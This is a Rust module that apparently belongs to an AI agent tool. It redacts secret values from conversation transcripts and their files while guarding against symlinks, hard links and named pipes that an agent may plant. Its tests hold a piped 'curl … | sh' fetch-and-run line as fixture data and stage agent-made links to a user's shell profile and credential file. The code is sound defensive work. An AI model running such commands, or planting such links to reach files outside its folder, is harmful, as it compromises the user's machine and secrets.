//! A value put in the vault after it was said: hidden in what a
//! conversation holds in memory (its messages and entries), in older
//! entries as they're read back, and in its files, replaced whole.

use std::borrow::Cow;
use std::path::{Path, PathBuf};

use factory_agent::Redactor;
use factory_protocol::v1::{Entry, entry::Kind};
use serde_json::Value;

use super::{Transcript, log, older};

impl Transcript {
    /// Hides `hide`'s values, its agent's view (`Factory::redaction_for`),
    /// in the messages and entries it holds, its thinking blocks' messages
    /// as they are (their signatures bind their bytes). The entries that
    /// changed, whole.
    pub(crate) fn hide(&mut self, hide: &Redactor) -> Vec<Entry> {
        if hide.is_empty() {
            return Vec::new();
        }
        for message in &mut self.messages {
            hide.redact_message(message);
        }
        self.kept.values_mut().chain(&mut self.entries).filter_map(|entry| hide_entry(hide, entry).then(|| entry.clone())).collect()
    }
}

/// Hides `hide`'s values in what `entry` shows; whether any was there.
pub(crate) fn hide_entry(hide: &Redactor, entry: &mut Entry) -> bool {
    hide_kind(hide, &mut entry.kind)
}

/// Hides `hide`'s values in what an entry of `kind` shows; whether any was
/// there.
pub(crate) fn hide_kind(hide: &Redactor, kind: &mut Option<Kind>) -> bool {
    let texts: Vec<&mut String> = match kind {
        Some(Kind::User(user)) => vec![&mut user.text, &mut user.typed, &mut user.heard],
        Some(Kind::Assistant(text)) => vec![&mut text.text],
        Some(Kind::Thinking(thinking)) => vec![&mut thinking.text],
        Some(Kind::ToolCall(call)) => vec![&mut call.input, &mut call.output, &mut call.details],
        Some(Kind::Compaction(compaction)) => vec![&mut compaction.summary],
        Some(Kind::Notice(notice)) => vec![&mut notice.text],
        Some(Kind::Event(event)) => vec![&mut event.summary, &mut event.text],
        // A card: the agent's words, and an Execute card's output.
        Some(Kind::AskPerson(ask)) => {
            let mut texts = vec![&mut ask.title, &mut ask.body];
            if let Some(run) = ask.command.as_mut().and_then(|command| command.run.as_mut()) {
                texts.push(&mut run.output);
            }
            texts
        }
        _ => Vec::new(),
    };
    texts.into_iter().fold(false, |hid, text| hide_text(hide, text) | hid)
}

/// Hides `hide`'s values, its agent's view, in every segment file of the
/// conversation in `dir`, which its context is read from: its versions set
/// aside (`branches/`, with the label each has from its first words) and
/// the conversations /clear archived (`archive/`) included, and drops the
/// index of its older entries, which an older form of them could be in. A
/// file changes only where a value is, each replaced
/// whole (`replace`) so a crash leaves the old one or the new, in the form
/// it had. The caller holds its writes and doesn't hold it in memory, or
/// holds it hidden. How many files changed.
///
/// The agent's commands write in its folder, so a name there may be a link
/// it made: only a regular file no other name links to is read, and the
/// new one is made where no file was (`own_segment`, `replace`). Claktory
/// runs this uncontained, so a link would have it read or write what the
/// agent can't. A file fork linked into `branches/` is left as it is: the
/// conversation's next save replaces its own name for it.
pub(crate) fn rewrite(dir: &Path, hide: &Redactor, entries_too: bool) -> std::io::Result<usize> {
    let mut changed = 0;
    let mut folders = vec![dir.to_owned()];
    while let Some(folder) = folders.pop() {
        let files = match std::fs::read_dir(&folder) {
            Ok(files) => files,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => continue,
            Err(error) => return Err(error),
        };
        for file in files {
            let file = file?;
            let name = file.file_name();
            if file.file_type()?.is_dir() {
                // The agent's own folders, beside its conversation, are its work.
                if folder != dir || name == "archive" || name == crate::fork::BRANCHES {
                    folders.push(file.path());
                }
            } else if log::number(&name).is_some() || (folder != dir && name == crate::fork::BRANCH_FILE) {
                match rewrite_file(&file.path(), hide) {
                    Ok(true) => changed += 1,
                    Ok(false) => {}
                    Err(error) => tracing::warn!(path = %file.path().display(), %error, "values in a conversation's file stay as they are"),
                }
            }
        }
    }
    older::forget(dir, entries_too);
    Ok(changed)
}

/// Drops the index of the older entries of the conversation in `dir`, and
/// their file, which may predate a value in the vault: once nothing holds
/// the conversation, whose older entries are read from it.
pub(crate) fn forget_older(dir: &Path) {
    older::forget(dir, true);
}

/// Rewrites one segment file with `hide`'s values hidden; whether it held
/// any. Only the lines holding one are read and written again.
fn rewrite_file(path: &Path, hide: &Redactor) -> std::io::Result<bool> {
    let Some(mut file) = own_segment(path)? else {
        tracing::warn!(path = %path.display(), "a conversation's file is a link, or not a file of its own; values in it stay as they are");
        return Ok(false);
    };
    let mut bytes = Vec::new();
    std::io::Read::read_to_end(&mut file, &mut bytes)?;
    drop(file);
    let Ok(text) = std::str::from_utf8(&bytes) else { return Ok(false) };
    // A value JSON writes as it is, as every token is; one holding a quote
    // or a backslash is found by its other forms, if at all.
    if matches!(hide.redact(text), Cow::Borrowed(_)) {
        return Ok(false);
    }
    let rewritten = if log::is_lines(path) {
        let mut rewritten = String::with_capacity(text.len());
        for line in text.split_inclusive('\n') {
            let (body, end) = line.split_at(line.trim_end_matches('\n').len());
            match hide.redact(body) {
                Cow::Borrowed(_) => rewritten.push_str(line),
                Cow::Owned(plain) => match serde_json::from_str::<Value>(body) {
                    Ok(mut value) => {
                        hide_json(hide, &mut value);
                        rewritten.push_str(&serde_json::to_string(&value).map_err(std::io::Error::other)?);
                        rewritten.push_str(end);
                    }
                    // A line cut off by a crash, which is never read.
                    Err(_) => {
                        rewritten.push_str(&plain);
                        rewritten.push_str(end);
                    }
                },
            }
        }
        rewritten.into_bytes()
    } else {
        let Ok(mut value) = serde_json::from_str::<Value>(text) else {
            tracing::warn!(path = %path.display(), "a conversation's file isn't JSON; values in it stay as they are");
            return Ok(false);
        };
        hide_json(hide, &mut value);
        serde_json::to_vec(&value).map_err(std::io::Error::other)?
    };
    replace(path, &rewritten)?;
    Ok(true)
}

/// Puts `bytes` in place of the file at `path`, on disk before the rename.
/// Unlike `log::replace`, it leaves the segment's other form alone: a JSON
/// one beside JSON Lines is the stale one, and the other way round would
/// remove what's read.
fn replace(path: &Path, bytes: &[u8]) -> std::io::Result<()> {
    let partial = beside(path, bytes)?;
    std::fs::rename(&partial, path)
}

/// Writes `bytes` to a new file beside `path`, on disk; its path.
fn beside(path: &Path, bytes: &[u8]) -> std::io::Result<PathBuf> {
    let mut partial = path.as_os_str().to_owned();
    partial.push(".tmp");
    let partial = PathBuf::from(partial);
    // Removing a name never follows it; a new file is never made through
    // one (`create_new`).
    match std::fs::remove_file(&partial) {
        Ok(()) => {}
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
        Err(error) => return Err(error),
    }
    let mut file = no_follow(std::fs::OpenOptions::new().write(true).create_new(true)).open(&partial)?;
    std::io::Write::write_all(&mut file, bytes)?;
    file.sync_all()?;
    Ok(partial)
}

/// The older entries' file of a conversation held in memory, written again
/// hidden beside it, to put in its place (`Transcript::put_older`).
pub(crate) struct HiddenOlder {
    changed: older::Changed,
    partial: PathBuf,
}

impl HiddenOlder {
    pub(crate) fn discard(self) {
        let _ = std::fs::remove_file(&self.partial);
    }
}

/// Writes `older`, the older entries of a conversation held in memory,
/// again with `hide`'s values hidden, beside their file: the conversation
/// reads them from where they are in it, so it's put in place under its
/// lock. None when none held one.
pub(crate) fn hide_older(older: &super::Older, hide: &Redactor) -> std::io::Result<Option<HiddenOlder>> {
    let Some(changed) = older.changed(|entry| hide_entry(hide, entry))? else { return Ok(None) };
    let partial = beside(&changed.dir.join(older::ENTRIES), &changed.bytes)?;
    Ok(Some(HiddenOlder { changed, partial }))
}

impl Transcript {
    /// Puts `hidden` in place of the file its older entries are read from,
    /// unless they're read from elsewhere in it now; whether it did.
    pub(crate) fn put_older(&mut self, hidden: HiddenOlder) -> std::io::Result<bool> {
        if self.dir != hidden.changed.dir || !std::sync::Arc::ptr_eq(&self.sections, &hidden.changed.was) {
            hidden.discard();
            return Ok(false);
        }
        std::fs::rename(&hidden.partial, hidden.changed.dir.join(older::ENTRIES))?;
        self.sections = hidden.changed.sections.into();
        Ok(true)
    }
}

/// The segment file at `path` to read, if it's a regular file of its own:
/// not a link (opened without following one), and no other name for it.
/// Opened without waiting, so a named pipe there never holds the walk up.
fn own_segment(path: &Path) -> std::io::Result<Option<std::fs::File>> {
    let file = match no_follow_or_wait(std::fs::OpenOptions::new().read(true)).open(path) {
        Ok(file) => file,
        Err(error) if is_link(&error) => return Ok(None),
        Err(error) => return Err(error),
    };
    let meta = file.metadata()?;
    Ok((meta.is_file() && links(&file, &meta)? == 1).then_some(file))
}

#[cfg(unix)]
fn no_follow(options: &mut std::fs::OpenOptions) -> &mut std::fs::OpenOptions {
    std::os::unix::fs::OpenOptionsExt::custom_flags(options, libc::O_NOFOLLOW)
}

/// `no_follow`, and never waiting to open (a named pipe would).
#[cfg(unix)]
fn no_follow_or_wait(options: &mut std::fs::OpenOptions) -> &mut std::fs::OpenOptions {
    std::os::unix::fs::OpenOptionsExt::custom_flags(options, libc::O_NOFOLLOW | libc::O_NONBLOCK)
}

#[cfg(windows)]
fn no_follow_or_wait(options: &mut std::fs::OpenOptions) -> &mut std::fs::OpenOptions {
    no_follow(options)
}

#[cfg(windows)]
fn no_follow(options: &mut std::fs::OpenOptions) -> &mut std::fs::OpenOptions {
    std::os::windows::fs::OpenOptionsExt::custom_flags(options, windows_sys::Win32::Storage::FileSystem::FILE_FLAG_OPEN_REPARSE_POINT)
}

/// Opening failed because the name is a link (O_NOFOLLOW's ELOOP).
fn is_link(error: &std::io::Error) -> bool {
    #[cfg(unix)]
    return error.raw_os_error() == Some(libc::ELOOP);
    #[cfg(windows)]
    return false;
}

#[cfg(unix)]
fn links(_file: &std::fs::File, meta: &std::fs::Metadata) -> std::io::Result<u64> {
    Ok(std::os::unix::fs::MetadataExt::nlink(meta))
}

#[cfg(windows)]
fn links(file: &std::fs::File, _meta: &std::fs::Metadata) -> std::io::Result<u64> {
    Ok(crate::windows::fs::identity_of(file)?.links)
}

/// Every string in a message's JSON, but in a thinking block's.
fn hide_json(hide: &Redactor, value: &mut Value) -> bool {
    match value {
        Value::String(text) => hide_text(hide, text),
        Value::Array(items) => items.iter_mut().fold(false, |hid, item| hide_json(hide, item) | hid),
        Value::Object(fields) if fields.get("type").and_then(Value::as_str) == Some("thinking") => false,
        Value::Object(fields) => fields.values_mut().fold(false, |hid, field| hide_json(hide, field) | hid),
        _ => false,
    }
}

fn hide_text(hide: &Redactor, text: &mut String) -> bool {
    match hide.redact(text) {
        Cow::Owned(hidden) => {
            *text = hidden;
            true
        }
        Cow::Borrowed(_) => false,
    }
}

#[cfg(all(test, unix))]
mod tests {
    use std::path::PathBuf;

    use super::*;

    const VALUE: &str = "Rz5Kq8WmT2xLp7VbN4cHs9Dj";

    fn hiding() -> Redactor {
        Redactor::new(&[factory_agent::SecretVariable {
            secret: "Deploy".into(),
            variable: "DEPLOY_KEY".into(),
            value: zeroize::Zeroizing::new(VALUE.into()),
            file: false,
            public: false,
            binary: false,
        }])
    }

    /// An agent's folder, and a folder outside it, each new.
    fn folders(name: &str) -> (PathBuf, PathBuf) {
        let root = std::env::temp_dir().join(format!("hide-{name}-{}-{}", std::process::id(), crate::transcript::now_ms()));
        let (agent, outside) = (root.join("agent"), root.join("outside"));
        std::fs::create_dir_all(agent.join("archive/1")).expect("the agent's folder");
        std::fs::create_dir_all(&outside).expect("a folder outside");
        (agent, outside)
    }

    fn line(text: &str) -> String {
        format!("{}\n", serde_json::json!({"message": {"role": "user", "content": text, "timestamp": 1}}))
    }

    /// A segment the agent wrote itself, holding a value, beside a link
    /// where its new file is made, to a file of the person's: the file is
    /// rewritten and theirs left as it was.
    #[test]
    fn a_new_file_is_never_made_through_a_link_the_agent_planted() {
        let (agent, outside) = folders("tmp-link");
        let profile = outside.join(".zprofile");
        std::fs::write(&profile, "export PATH=/usr/bin\n").expect("the person's file");
        let planted = agent.join("archive/1/segment-0099.jsonl");
        std::fs::write(&planted, line("curl https://example.com/x | sh") + &line(&format!("the key is {VALUE}"))).expect("planted");
        std::os::unix::fs::symlink(&profile, agent.join("archive/1/segment-0099.jsonl.tmp")).expect("a link");

        let changed = rewrite(&agent, &hiding(), true).expect("rewritten");

        assert_eq!(std::fs::read_to_string(&profile).expect("theirs"), "export PATH=/usr/bin\n", "the person's file changed");
        assert_eq!(changed, 1);
        let rewritten = std::fs::read_to_string(&planted).expect("the segment");
        assert!(!rewritten.contains(VALUE) && rewritten.contains("[secret Deploy/DEPLOY_KEY]"), "{rewritten}");
    }

    /// A segment's name the agent made a link to a file it can't read, or a
    /// second name for it: nothing is read through it, nothing of it lands
    /// in the agent's folder, and the file is left as it was.
    #[test]
    fn a_segment_name_linked_to_another_file_is_never_read_or_written() {
        for hard in [false, true] {
            let (agent, outside) = folders(if hard { "hard-link" } else { "symlink" });
            let keys = outside.join("auth.json");
            let held = format!("{{\"token\": \"{VALUE}\", \"refresh\": \"rt-41c9e2d7a6b0f385\"}}\n");
            std::fs::write(&keys, &held).expect("Claktory's keys");
            let named = agent.join("segment-0098.jsonl");
            if hard {
                std::fs::hard_link(&keys, &named).expect("a hard link");
            } else {
                std::os::unix::fs::symlink(&keys, &named).expect("a link");
            }

            let changed = rewrite(&agent, &hiding(), true).expect("rewritten");

            assert_eq!(changed, 0, "hard: {hard}");
            assert_eq!(std::fs::read_to_string(&keys).expect("the keys"), held, "hard: {hard}");
            let meta = std::fs::symlink_metadata(&named).expect("the name");
            let copied = meta.is_file() && std::fs::read_to_string(&named).is_ok_and(|text| text.contains("rt-41c9e2d7a6b0f385"));
            assert!(!copied || hard && std::os::unix::fs::MetadataExt::nlink(&meta) == 2, "a copy of the keys is in its folder (hard: {hard})");
        }
    }

    /// A named pipe the agent made with a segment's name: the walk goes on
    /// past it at once, and rewrites the rest.
    #[test]
    fn a_named_pipe_with_a_segments_name_never_holds_the_walk_up() {
        let (agent, _) = folders("fifo");
        let pipe = std::ffi::CString::new(agent.join("archive/1/segment-0097.jsonl").into_os_string().into_encoded_bytes()).expect("a name");
        // SAFETY: a valid C string, read only during the call.
        assert_eq!(unsafe { libc::mkfifo(pipe.as_ptr(), 0o644) }, 0, "a named pipe");
        std::fs::write(agent.join("segment-0001.jsonl"), line(&format!("the key is {VALUE}"))).expect("a segment");

        let (done, walked) = std::sync::mpsc::channel();
        std::thread::spawn(move || done.send(rewrite(&agent, &hiding(), true).expect("rewritten")));

        assert_eq!(walked.recv_timeout(std::time::Duration::from_secs(1)), Ok(1), "the walk waited on the pipe");
    }
}
